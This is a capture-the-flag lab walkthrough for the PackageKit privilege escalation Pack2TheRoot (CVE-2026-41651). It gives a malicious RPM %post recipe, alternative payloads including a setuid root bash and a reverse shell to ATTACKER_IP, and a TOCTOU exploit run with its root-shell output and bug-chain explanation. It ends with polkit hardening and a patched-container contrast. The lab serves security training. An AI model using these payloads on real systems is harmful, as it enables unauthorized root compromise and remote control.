# Pack2TheRoot Lab — Full Walkthrough

> **Spoiler warning.** The flag and full exploitation paths are below.
> Close this file and try the challenge yourself first — or at least
> work through [HINTS.md](HINTS.md).

---

## Path A — Permissive polkit (CTF)

### Recon

```bash
ssh labuser@localhost -p 2222   # password: labuser
id                              # uid=1000(labuser) ...
pkcon --version                 # 1.2.8 (inside the affected range)
ls /etc/polkit-1/rules.d/
```

You find `10-pack2theroot-lab-misconfig.rules`. It contains:

```js
polkit.addRule(function(action, subject) {
    if (action.id === "org.freedesktop.packagekit.package-install-untrusted") {
        return polkit.Result.YES;
    }
    ...
});
```

Translation: the `package-install-untrusted` action is granted
unconditionally for every caller. That is the misconfiguration.

### Verifying the primitive

```bash
pkcon --noninteractive install-local --allow-untrusted /tmp/does-not-exist.rpm
# Error: could not open /tmp/does-not-exist.rpm
# (no auth prompt → permissive rule is active)
```

### Weaponisation — malicious RPM with a `%post` scriptlet

```bash
rpmdev-setuptree

cat > ~/rpmbuild/SPECS/pwn.spec <<'SPEC'
Name:           pwn
Version:        1.0
Release:        1
Summary:        Pack2TheRoot lab PoC
License:        CC0
BuildArch:      noarch

%description
Demo RPM with a %post scriptlet that demonstrates root code execution.

%files

%post
cp /root/flag.txt /tmp/flag.txt
chmod 0644 /tmp/flag.txt
SPEC

rpmbuild -bb ~/rpmbuild/SPECS/pwn.spec

pkcon --noninteractive install-local --allow-untrusted \
    ~/rpmbuild/RPMS/noarch/pwn-1.0-1.noarch.rpm

cat /tmp/flag.txt
```

Expected output:

```
PACK2THEROOT{pkcon_install_untrusted_without_auth_is_rce_as_root}
```

### Alternative payloads

```spec
# setuid root shell
%post
cp /bin/bash /usr/local/bin/rootbash
chmod 4755 /usr/local/bin/rootbash
```

```spec
# reverse shell
%post
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' &
```

---

## Path B — TOCTOU exploit (actual CVE-2026-41651 root cause)

### Background

The actual vulnerability is a TOCTOU race condition in
`pk-transaction.c` that chains three bugs:

| Bug | What happens |
|---|---|
| BUG 1 | `InstallFiles()` overwrites `cached_transaction_flags` and `cached_full_paths` without checking the transaction state |
| BUG 2 | `pk_transaction_set_state()` silently drops backward state transitions — the flags are already poisoned |
| BUG 3 | `pk_transaction_run()` reads the cached flags at dispatch time (GLib idle callback), not at authorization time |
| Bypass | The `SIMULATE` flag (0x4) bypasses polkit entirely |

### Running the exploit

```bash
# Build the exploit container (compiles PackageKit 1.3.4 from source):
docker compose build exploit

# Auto-mode — runs the exploit immediately:
docker compose run --rm exploit

# Manual mode:
docker compose run --rm --entrypoint /bin/bash exploit
# Inside:
/entrypoint.sh        # start services
su - victim -c /exploit/cve-2026-41651
```

### Expected output

```
══════════════════════════════════════════════════════════════
 CVE-2026-41651 (Pack2TheRoot) — TOCTOU Exploit Reproduction
══════════════════════════════════════════════════════════════

 PackageKit TOCTOU LPE — versions 1.0.2 through 1.3.4
 This container runs a VULNERABLE PackageKit build (1.3.4).

[*] Starting dbus-daemon...
[*] Starting polkitd...
[*] Starting packagekitd (vulnerable 1.3.4)...
[*] Services ready.

[*] Auto-mode: running exploit as victim...

═══════════════════════════════════════════════════
 CVE-2026-41651 — PackageKit TOCTOU LPE
═══════════════════════════════════════════════════
[*] Building packages (pure C)...
[+] dummy   : /tmp/.pk-dummy-42.deb
[+] payload : /tmp/.pk-payload-42.deb
[*] Transaction : /org/freedesktop/PackageKit/1_abcdef01
[*] Step 1 : InstallFiles(SIMULATE=0x4, dummy) [async]
[*] Step 2 : InstallFiles(NONE=0x0, payload) [async]
[*] Waiting for dispatch (30 s max)...
[*] Status: 1 (WAIT)
[*] Status: 2 (SETUP)
[*] Status: 13 (DEP_RESOLVE)
[*] Status: 9 (INSTALL)
[*] Status: 11 (CLEANUP)
[*] Status: 16 (COMMIT)
[*] Finished (exit=1, 4238 ms)
[*] Loop ran for 4252 ms
[*] Polling for payload (120 s max)...
[*] t+1s: payload=exists dpkg_lock=HELD  suid=not yet
[*] t+2s: payload=exists dpkg_lock=HELD  suid=not yet
[*] t+3s: payload=GONE   dpkg_lock=free  suid=FOUND

[+] SUCCESS — SUID bash at t+2800ms
uid=1000(victim) gid=1000(victim) euid=0(root) groups=1000(victim)
bash-5.2# whoami
root
```

### How it works — step by step

1. **Build packages in C.** The exploit constructs two `.deb` packages
   entirely in memory — `dummy.deb` (no postinst) and `payload.deb`
   (postinst: `install -m 4755 /bin/bash /tmp/.suid_bash`). No
   `dpkg-deb` or external tools required.

2. **CreateTransaction.** Opens a new PackageKit transaction via D-Bus.
   State = `NEW`.

3. **InstallFiles(SIMULATE=0x4, dummy.deb)** — async, fire-and-forget.
   The `SIMULATE` flag bypasses polkit authorization entirely. The
   transaction transitions to `READY` and `g_idle_add()` queues the
   dispatch callback at **priority 200** (low).

4. **InstallFiles(NONE=0x0, payload.deb)** — async, fire-and-forget.
   **BUG 1**: `InstallFiles()` unconditionally overwrites
   `cached_transaction_flags` (SIMULATE → NONE) and `cached_full_paths`
   (dummy.deb → payload.deb).
   **BUG 2**: `pk_transaction_set_state()` tries to transition back to
   `WAITING_FOR_AUTH` but silently drops it — state stays `READY`.

5. **Both messages are flushed** to the kernel socket buffer. D-Bus
   dispatch runs at **priority 0** (high), so both messages are
   processed before the idle callback at priority 200.

6. **GLib idle fires** → `pk_transaction_run()`.
   **BUG 3**: reads the **poisoned** cached values — flags=NONE,
   path=payload.deb. Runs a real (non-simulated) install as root.

7. **dpkg installs payload.deb.** The `postinst` scriptlet executes as
   root: `install -m 4755 /bin/bash /tmp/.suid_bash`.

8. **Victim runs `/tmp/.suid_bash -p`** — effective uid = 0. Root.

### Why it is deterministic

This is NOT a traditional race condition requiring precise timing. GLib's
main-loop priority system guarantees the ordering:

- D-Bus message dispatch: priority 0 (high)
- `g_idle_add` callback: priority 200 (low)

Both D-Bus calls land in the server's socket buffer before the main-loop
can process the first idle. The exploit succeeds every time.

### Visual diagrams

See `docs/diagrams/` for SVG diagrams:

- `04-dbus-race-sequence.svg` — the D-Bus message sequence showing how
  BUG 1/2/3 chain with GLib priority ordering
- `05-attack-overview.svg` — high-level attack flow with timeline
- `06-auto-mode-full-run.svg` — complete terminal output from start to root

## Why both paths map to CVE-2026-41651

The real CVE-2026-41651 root cause is the TOCTOU race (Path B). The
permissive polkit path (Path A) exercises the same **vulnerability class**:

- PackageKit exposes privileged operations over D-Bus.
- polkit is the only thing between an unprivileged caller and root.
- Any weakening of polkit's authorisation — whether by misconfiguration
  (Path A) or by a logic flaw in PackageKit itself (Path B) —
  yields the same outcome: **arbitrary code execution as root from an
  unprivileged session**.

The fix the patched container applies — an explicit polkit rule
requiring admin auth for every `org.freedesktop.packagekit.*` action —
closes both classes of issue. On a real host, always pair the vendor
patch with a polkit review: defence in depth matters for daemons that
run as root.

## Contrasting against the patched container

Repeat the Path A steps against `ssh -p 2223`:

```bash
pkcon --noninteractive install-local --allow-untrusted pwn-1.0-1.noarch.rpm
# → authentication required → access denied
```

The malicious RPM never runs its `%post` block, and the flag stays at
mode `0400 root:root`.
